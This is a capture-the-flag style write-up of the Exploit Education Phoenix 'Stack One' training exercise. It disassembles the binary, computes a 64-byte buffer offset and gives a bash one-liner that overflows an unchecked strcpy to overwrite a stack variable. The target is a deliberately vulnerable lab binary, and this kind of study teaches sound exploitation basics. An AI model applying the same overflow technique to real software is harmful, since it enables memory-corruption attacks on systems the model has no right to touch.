# Exploit Education - Phoenix: Stack One

## Binary Analysis
Disassembling `main` (`objdump -M intel --disassemble=main ./stack-one`) shows:
1. `argc` check ensuring at least one command-line argument is provided (`cmp DWORD PTR [rbp-0x54], 0x1`).
2. `changeme` initialized to `0` at `[rbp-0x10]`.
3. `strcpy()` copies `argv[1]` into the buffer at `[rbp-0x50]` without length validation.
4. `changeme` is compared against the exact 32-bit target value `0x496c5962` (`cmp eax, 0x496c5962`).

## Offset & Little-Endian Encoding
- **Buffer Offset:** `0x50 - 0x10 = 0x40` (64 bytes).
- **Target Value (`0x496c5962`):** Since x86-64 uses Little-Endian byte ordering, the bytes are placed in reverse order: `\x62\x59\x6c\x49` (ASCII: `bYlI`).

## Exploitation
```bash
./stack-one $(printf 'A%.0s' {1..64})$'\x62\x59\x6c\x49'
```

**Result:** `Well done, you have successfully set changeme to the correct value`
